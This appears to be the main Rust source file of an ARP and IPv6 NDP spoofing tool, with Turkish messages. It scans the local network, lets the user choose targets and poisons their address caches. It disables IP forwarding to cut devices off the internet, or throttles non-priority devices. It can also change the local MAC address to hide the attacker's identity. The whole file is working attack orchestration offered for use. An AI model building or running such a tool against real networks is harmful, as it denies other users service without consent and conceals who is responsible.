#[macro_export]
macro_rules! out {
    ($($arg:tt)*) => {{
        use std::io::Write as _;
        let mut stdout = std::io::stdout().lock();
        let _ = write!(stdout, $($arg)*);
        let _ = stdout.flush();
    }};
}

#[macro_export]
macro_rules! say {
    ($($arg:tt)*) => {{
        use std::io::Write as _;
        let mut stdout = std::io::stdout().lock();
        let _ = writeln!(stdout, $($arg)*);
        let _ = stdout.flush();
    }};
}

mod cli;
mod identity;
mod names;
mod net;
mod packet;
mod qos;
mod scan;
mod shared;
mod spoof;
mod ui;

use std::collections::HashSet;
use std::io::Write as _;
use std::net::Ipv4Addr;
use std::panic::AssertUnwindSafe;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::thread;
use std::time::{Duration, Instant};

use pnet::datalink::{self, Channel, Config, DataLinkReceiver, DataLinkSender};
use pnet::util::MacAddr;

use crate::cli::Options;
use crate::names::DeviceNames;
use crate::net::{
    detect_network, has_cap_net_admin, has_cap_net_raw, lookup_gateway_mac_in_cache,
    resolve_gateway_mac, spawn_router_solicitation, ForwardGuard, NetworkInfo,
};
use crate::qos::{QosGuard, DEFAULT_LIMIT_KBIT};
use crate::scan::{
    interruptible_sleep, scan_full_subnet, scan_pass, wait_for_quiet, DEFAULT_QUIET_MS,
    DISCOVER_PASSES, DISCOVER_PASS_GAP_MS, INITIAL_SCAN_WAIT_MS,
};
use crate::shared::{AttackMode, Device, Shared};
use crate::spoof::{restore_network, spawn_background_scanner, spawn_reader, spawn_spoof_sender};
use crate::ui::{ask_attack_mode, ask_hide_id, ask_limit_kbit, choose_targets, spawn_display};

static VERBOSE: AtomicBool = AtomicBool::new(false);
static START_TIME: OnceLock<Instant> = OnceLock::new();

/// `--verbose` veya `ARP_SPOOF_DEBUG=1` acikken stderr'a zaman damgali log yazar.
pub fn dbg(msg: &str) {
    if !VERBOSE.load(Ordering::Relaxed) {
        return;
    }
    let elapsed = START_TIME.get_or_init(Instant::now).elapsed();
    let mut err = std::io::stderr().lock();
    let _ = writeln!(err, "[DEBUG +{:>8.3}s] {}", elapsed.as_secs_f64(), msg);
    let _ = err.flush();
}

fn main() {
    let opts = match cli::parse_args(std::env::args().skip(1)) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("❌ {}", e);
            eprintln!();
            eprintln!("{}", cli::USAGE);
            std::process::exit(2);
        }
    };

    if opts.help {
        print!("{}", cli::USAGE);
        return;
    }

    if !has_cap_net_raw() {
        eprintln!("❌ Root yetkisi veya CAP_NET_RAW gerekli!");
        eprintln!(
            "   sudo ile çalıştır veya: sudo setcap cap_net_raw+ep ./target/release/arp_spoof"
        );
        eprintln!("   (Kesme ve bant modu yönlendirme/tc için ayrıca CAP_NET_ADMIN ister.)");
        std::process::exit(1);
    }

    let verbose = opts.verbose || matches!(std::env::var("ARP_SPOOF_DEBUG").as_deref(), Ok("1"));
    VERBOSE.store(verbose, Ordering::Relaxed);
    START_TIME.get_or_init(Instant::now);

    if let Err(e) = run(opts) {
        eprintln!("❌ {}", e);
        let _ = std::io::stderr().flush();
        std::process::exit(1);
    }
}

type BoxedSender = Box<dyn DataLinkSender>;
type BoxedReceiver = Box<dyn DataLinkReceiver>;

fn open_channel(net: &NetworkInfo) -> Result<(BoxedSender, BoxedReceiver), String> {
    let config = Config {
        read_timeout: Some(Duration::from_millis(50)),
        write_timeout: Some(Duration::from_millis(100)),
        promiscuous: true,
        ..Default::default()
    };
    match datalink::channel(&net.interface, config) {
        Ok(Channel::Ethernet(tx, rx)) => Ok((tx, rx)),
        Ok(_) => Err("Desteklenmeyen datalink kanal tipi!".to_string()),
        Err(e) => Err(format!("Datalink kanalı açılamadı: {}", e)),
    }
}

fn fit_name(name: Option<&str>, width: usize) -> String {
    let text = name.unwrap_or("");
    let mut out: String = if text.chars().count() > width {
        text.chars().take(width.saturating_sub(1)).collect()
    } else {
        text.to_string()
    };
    if text.chars().count() > width && width > 0 {
        out.push('…');
    }
    let len = out.chars().count();
    out.push_str(&" ".repeat(width.saturating_sub(len)));
    out
}

fn print_selected_targets(selected: &[Device], names: &DeviceNames, local_mac: MacAddr) {
    for dev in selected {
        let name = names
            .get(dev.mac)
            .map(|n| format!(" — {}", n))
            .unwrap_or_default();
        let local = if dev.mac == local_mac {
            " (bu cihaz)"
        } else {
            ""
        };
        say!("   • {} ({}){}{}", dev.ip, dev.mac, name, local);
    }
}

fn print_discovery_report(
    shared: &Shared,
    net: &NetworkInfo,
    stats: &scan::ScanStats,
    elapsed: Duration,
    passes: u32,
) {
    let mut v4 = shared.snapshot_targets_v4(true);
    v4.sort_by_key(|(ip, _)| ip.octets());
    let mut v6 = shared.snapshot_targets_v6(true);
    v6.sort_by_key(|(ip, _)| ip.octets());

    let unique_macs: HashSet<MacAddr> = v4
        .iter()
        .map(|(_, mac)| *mac)
        .chain(v6.iter().map(|(_, mac)| *mac))
        .collect();
    let v4_macs: HashSet<MacAddr> = v4.iter().map(|(_, mac)| *mac).collect();
    let v6_macs: HashSet<MacAddr> = v6.iter().map(|(_, mac)| *mac).collect();
    let dual_stack = v4_macs.intersection(&v6_macs).count();
    let (first, last) = net.scan_host_range();
    let host_count = if last >= first {
        u64::from(last - first) + 1
    } else {
        0
    };
    let link_type = if net.is_wireless { "Wi-Fi" } else { "Kablolu" };
    let gw_v6 = net
        .gateway_ipv6()
        .map(|a| a.to_string())
        .unwrap_or_else(|| "bilinmiyor".to_string());

    say!();
    say!("==================================================");
    say!("🔎 AĞ KEŞFİ TAMAMLANDI ({:.2}s)", elapsed.as_secs_f64());
    say!("==================================================");
    say!(
        "🌐 Arayüz: {} ({}) — yerel {}/{} ({})",
        net.interface.name,
        link_type,
        net.local_ip,
        net.local_prefix,
        net.local_mac
    );
    say!(
        "🚪 Gateway: {} ({})  IPv6: {}",
        net.gateway_ip,
        net.gateway_mac,
        gw_v6
    );
    say!(
        "🔎 Tarama: {} – {} (/{}, {} adres, {} tur; {} yeni ARP, {} yenileme, {} atlandı)",
        Ipv4Addr::from(first),
        Ipv4Addr::from(last),
        net.scan_prefix,
        host_count,
        passes,
        stats.probed,
        stats.refreshed,
        stats.skipped
    );
    say!(
        "📱 Bulunan: {} IPv4 adres, {} IPv6 adres ({} benzersiz MAC, {} çift yığınlı)",
        v4.len(),
        v6.len(),
        unique_macs.len(),
        dual_stack
    );
    if v4.is_empty() && v6.is_empty() {
        say!("   ⚠️  Cihaz bulunamadı (ağ sessiz veya istemci izolasyonu olabilir).");
    } else {
        let names = DeviceNames::load();
        say!(
            "   {:<39} {:<17} {:<24} TÜR",
            "IP ADRESİ",
            "MAC ADRESİ",
            "İSİM"
        );
        say!("   {}", "-".repeat(88));
        for (ip, mac) in &v4 {
            say!(
                "   {:<39} {:<17} {:<24} IPv4",
                ip,
                mac,
                fit_name(names.get(*mac), 24)
            );
        }
        for (ip, mac) in &v6 {
            say!(
                "   {:<39} {:<17} {:<24} IPv6",
                ip,
                mac,
                fit_name(names.get(*mac), 24)
            );
        }
    }
    say!("==================================================");
}

fn run_discover(
    shared: &Arc<Shared>,
    tx: &Arc<Mutex<Box<dyn DataLinkSender>>>,
    net: &Arc<NetworkInfo>,
) -> Result<(), String> {
    let started = Instant::now();
    let mut stats = scan::ScanStats::default();
    let mut passes = 0u32;
    for pass in 0..DISCOVER_PASSES {
        if !shared.is_running() {
            break;
        }
        let round = scan_pass(tx, net, shared, None);
        stats.merge(round);
        shared.scan_cycles.fetch_add(1, Ordering::Relaxed);
        passes += 1;
        dbg(&format!(
            "discover scan pass {}/{}: probed={} refreshed={} skipped={}",
            pass + 1,
            DISCOVER_PASSES,
            round.probed,
            round.refreshed,
            round.skipped
        ));
        if pass + 1 < DISCOVER_PASSES
            && !interruptible_sleep(shared, Duration::from_millis(DISCOVER_PASS_GAP_MS), None)
        {
            break;
        }
    }
    // Son turun cevaplarinin (gec gelen Wi-Fi yanitlari dahil) toplanmasi.
    wait_for_quiet(shared, Duration::from_millis(INITIAL_SCAN_WAIT_MS), None);
    if !shared.is_running() {
        say!("⚠️  Keşif sinyal ile iptal edildi.");
    }
    print_discovery_report(shared, net, &stats, started.elapsed(), passes);
    shared.running.store(false, Ordering::SeqCst);
    Ok(())
}

fn run(opts: Options) -> Result<(), String> {
    let quiet = opts.quiet_ms.unwrap_or(DEFAULT_QUIET_MS);
    let mut limit_kbit = opts.limit_kbit.unwrap_or(DEFAULT_LIMIT_KBIT);
    let shared = Arc::new(Shared::new(Duration::from_millis(quiet)));

    {
        let shared_sig = shared.clone();
        ctrlc::set_handler(move || {
            let was_running = shared_sig.is_running();
            shared_sig.running.store(false, Ordering::SeqCst);
            if was_running {
                dbg("SIGINT/SIGTERM alındı; kapatma istendi");
            }
        })
        .map_err(|e| format!("Sinyal işleyici kaydedilemedi: {}", e))?;
    }

    {
        let shared_panic = shared.clone();
        let default_hook = std::panic::take_hook();
        std::panic::set_hook(Box::new(move |info| {
            shared_panic.running.store(false, Ordering::SeqCst);
            default_hook(info);
        }));
    }

    // Korunma sorusu --hide-id verilmediyse sorulur.
    let hide_id = if opts.hide_id {
        true
    } else {
        match ask_hide_id(&shared) {
            Some(v) => v,
            None => {
                shared.running.store(false, Ordering::SeqCst);
                say!("👋 Korunma seçilmedi, çıkılıyor.");
                return Ok(());
            }
        }
    };

    let pre_net = detect_network(&opts)?;
    let identity_guard = if hide_id {
        Some(identity::IdentityGuard::apply(
            &pre_net.interface.name,
            pre_net.local_mac,
        )?)
    } else {
        None
    };
    if !shared.is_running() {
        say!("👋 Kapatma istendi, çıkılıyor.");
        return Ok(());
    }
    let mut net = if identity_guard.is_some() {
        detect_network(&opts)?
    } else {
        pre_net
    };

    say!("🚀 ARP + NDP SPOOF (Hibrit, IPv4 + IPv6)");
    let link_type = if net.is_wireless { "Wi-Fi" } else { "Kablolu" };
    say!(
        "🌐 Arayüz: {} ({}) — yerel {}/{} ({})",
        net.interface.name,
        link_type,
        net.local_ip,
        net.local_prefix,
        net.local_mac
    );
    say!(
        "🚪 Gateway: {}  🎯 Tarama prefix: /{}  ⏱️  Sessizlik: {} ms",
        net.gateway_ip,
        net.scan_prefix,
        opts.quiet_ms.unwrap_or(DEFAULT_QUIET_MS)
    );

    let (mut tx_raw, mut rx_raw) = open_channel(&net)?;

    let gateway_mac = if let Some(mac) = lookup_gateway_mac_in_cache(&net) {
        dbg(&format!("gateway MAC /proc/net/arp'tan: {}", mac));
        mac
    } else {
        say!("🔍 Gateway MAC adresi ARP ile çözülüyor...");
        resolve_gateway_mac(&mut tx_raw, &mut rx_raw, &net)
            .ok_or_else(|| "Gateway MAC adresi çözülemedi!".to_string())?
    };
    net.gateway_mac = gateway_mac;
    say!("🚪 Gateway MAC: {}", gateway_mac);

    if net.local_ipv6.is_some() {
        dbg("IPv6 link-local mevcut; RS arka planda gönderilecek");
    } else {
        say!("ℹ️  IPv6 link-local adres yok; IPv6 spoof devre dışı.");
    }

    let net = Arc::new(net);
    let tx = Arc::new(Mutex::new(tx_raw));

    // Reader baştan çalışır: pasif ARP/NDP keşfi ve RA ile gateway IPv6
    // öğrenimi mod seçimi/ön tarama ile paralel ilerler.
    let _reader_handle = spawn_reader(rx_raw, shared.clone(), net.clone(), tx.clone());

    // İlk IPv6 all-nodes echo isteği her tarama turunun başında
    // scan_full_subnet tarafından gönderilir (açılıştaki ilk tur dahil).
    // Gateway IPv6 adresini engellemeden öğrenmek için asenkron RS denemeleri.
    let _rs_handle = if net.local_ipv6.is_some() {
        Some(spawn_router_solicitation(
            tx.clone(),
            net.clone(),
            shared.clone(),
        ))
    } else {
        None
    };

    if opts.discover {
        return run_discover(&shared, &tx, &net);
    }

    // İlk ARP taraması mod seçimi istemiyle paralel çalışır; hedefli modlarda
    // picker kendi taramasını yaptığı için ön tarama atlanır.
    let initial_cancel = Arc::new(AtomicBool::new(false));
    let skip_initial = matches!(
        opts.mode,
        Some(AttackMode::Single | AttackMode::ExceptOne | AttackMode::Priority)
    );
    let initial_handle = if skip_initial {
        None
    } else {
        let shared_scan = shared.clone();
        let tx_scan = tx.clone();
        let net_scan = net.clone();
        let cancel_scan = initial_cancel.clone();
        Some(thread::spawn(move || {
            let stats = scan_full_subnet(
                &tx_scan,
                &net_scan,
                &shared_scan,
                Duration::from_millis(INITIAL_SCAN_WAIT_MS),
                Some(&cancel_scan),
            );
            shared_scan.scan_cycles.fetch_add(1, Ordering::Relaxed);
            dbg(&format!(
                "initial scan: probed={} refreshed={} skipped={}",
                stats.probed, stats.refreshed, stats.skipped
            ));
        }))
    };

    let mode = match opts.mode {
        Some(m) => m,
        None => match ask_attack_mode(&shared) {
            Some(m) => m,
            None => {
                initial_cancel.store(true, Ordering::SeqCst);
                if let Some(h) = initial_handle {
                    let _ = h.join();
                }
                shared.running.store(false, Ordering::SeqCst);
                say!("👋 Mod seçilmedi, çıkılıyor.");
                return Ok(());
            }
        },
    };

    match mode {
        AttackMode::Everyone => {
            if let Some(h) = initial_handle {
                let _ = h.join();
            }
            if !shared.is_running() {
                say!("👋 Kapatma istendi, çıkılıyor.");
                return Ok(());
            }
            let found4 = shared.snapshot_targets_v4(true).len();
            let found6 = shared.snapshot_targets_v6(true).len();
            say!(
                "✅ Başlangıç taraması: {} IPv4, {} IPv6 cihaz",
                found4,
                found6
            );
        }
        AttackMode::Single | AttackMode::ExceptOne | AttackMode::Priority => {
            initial_cancel.store(true, Ordering::SeqCst);
            if let Some(h) = initial_handle {
                let _ = h.join();
            }
            if !shared.is_running() {
                say!("👋 Kapatma istendi, çıkılıyor.");
                return Ok(());
            }
            if mode == AttackMode::Priority && !has_cap_net_admin() {
                shared.running.store(false, Ordering::SeqCst);
                return Err("Bant önceliği modu için CAP_NET_ADMIN (root) gerekli! \
                     tc/qdisc ve yönlendirme sysctl'leri bu yetkiyi ister."
                    .to_string());
            }
            let selected = match choose_targets(&shared, &tx, &net, mode) {
                Some(v) => v,
                None => {
                    shared.running.store(false, Ordering::SeqCst);
                    say!("👋 Hedef seçilmedi, çıkılıyor.");
                    return Ok(());
                }
            };
            if !shared.is_running() {
                say!("👋 Kapatma istendi, çıkılıyor.");
                return Ok(());
            }
            let names = DeviceNames::load();
            say!();
            if mode == AttackMode::Single {
                say!("🎯 {} hedef kilitlendi:", selected.len());
                print_selected_targets(&selected, &names, net.local_mac);
                say!("   Saldırı yalnızca bu cihazlara uygulanacak.");
                shared.set_pinned(selected);
            } else if mode == AttackMode::Priority {
                say!("🚦 {} öncelikli cihaz:", selected.len());
                print_selected_targets(&selected, &names, net.local_mac);
                // CLI'da --limit-kbit verilmediyse sınırı burada sor.
                if opts.limit_kbit.is_none() {
                    match ask_limit_kbit(&shared, limit_kbit) {
                        Some(v) => limit_kbit = v,
                        None => {
                            shared.running.store(false, Ordering::SeqCst);
                            say!("👋 Bant sınırı alınamadı, çıkılıyor.");
                            return Ok(());
                        }
                    }
                }
                if !shared.is_running() {
                    say!("👋 Kapatma istendi, çıkılıyor.");
                    return Ok(());
                }
                say!(
                    "   Bu cihazlar tam hızda kalacak; diğerleri {} KB/s ile sınırlanacak.",
                    limit_kbit / 8
                );
                say!("   Diğer cihazların interneti yönlendirme ile açık kalacak.");
                shared
                    .qos_limit_kbit
                    .store(u64::from(limit_kbit), Ordering::Relaxed);
                shared.set_prioritized(selected);
            } else {
                say!("🛡️  {} korunan cihaz:", selected.len());
                print_selected_targets(&selected, &names, net.local_mac);
                say!("   Bu cihazlar hariç tüm ağ kesilecek.");
                shared.set_excluded(selected);
            }
            // Seçimden önce toplanmış kapsam dışı kayıtları listelerden çıkar.
            shared.retain_allowed();
        }
    }

    // "Sadece kes" hedefi: yönlendirme açıksa kapat (çıkışta geri alınır).
    // Bant modunda ise diğer cihazların interneti için yönlendirme açık kalır.
    // Mod/hedef onaylanmadan sysctl'e dokunulmaz.
    let mut fwd_guard = if mode == AttackMode::Priority {
        ForwardGuard::enable_for_priority(net.local_ipv6.is_some())?
    } else {
        ForwardGuard::enforce()
    };
    if !shared.is_running() {
        fwd_guard.restore();
        return Ok(());
    }

    let qos = if mode == AttackMode::Priority {
        say!(
            "🚦 Bant sınırları uygulanıyor (önceliksiz cihaz başına {} KB/s)...",
            limit_kbit / 8
        );
        let guard = QosGuard::apply(&net, limit_kbit, opts.qos_force)
            .map_err(|e| format!("Bant qdisc'i kurulamadı: {}", e))?;
        guard
            .sync(&shared)
            .map_err(|e| format!("Bant kuralları uygulanamadı: {}", e))?;
        Some(Arc::new(guard))
    } else {
        None
    };

    shared.attack_active.store(true, Ordering::SeqCst);

    let run_result = std::panic::catch_unwind(AssertUnwindSafe(|| {
        let _display_handle = spawn_display(shared.clone(), net.clone());
        let _sender_handle =
            spawn_spoof_sender(tx.clone(), shared.clone(), net.clone(), qos.clone());
        let _bg_handle = if mode == AttackMode::Single {
            shared.bg_alive.store(false, Ordering::SeqCst);
            None
        } else {
            Some(spawn_background_scanner(
                tx.clone(),
                shared.clone(),
                net.clone(),
            ))
        };

        while shared.is_running() {
            thread::sleep(Duration::from_millis(100));
        }
    }));

    if run_result.is_err() {
        dbg("ana döngüde panik yakalandı; kurtarma yapılacak");
        shared.running.store(false, Ordering::SeqCst);
    }
    dbg("main loop exited");

    let t_wait = Instant::now();
    let deadline = Instant::now() + Duration::from_secs(3);
    while shared.alive_count() > 0 && Instant::now() < deadline {
        thread::sleep(Duration::from_millis(20));
    }
    dbg(&format!(
        "thread wait done in {:?}, alive: {} ({})",
        t_wait.elapsed(),
        shared.alive_count(),
        shared.alive_report()
    ));

    shared.attack_active.store(false, Ordering::SeqCst);
    restore_network(&tx, &shared, &net);
    if let Some(qos) = &qos {
        qos.restore();
    }
    fwd_guard.restore();
    if let Some(guard) = &identity_guard {
        guard.restore();
    }

    dbg("restore_network returned");
    say!("👋 Uygulama kapandı");
    let _ = std::io::stdout().flush();
    let _ = std::io::stderr().flush();
    Ok(())
}
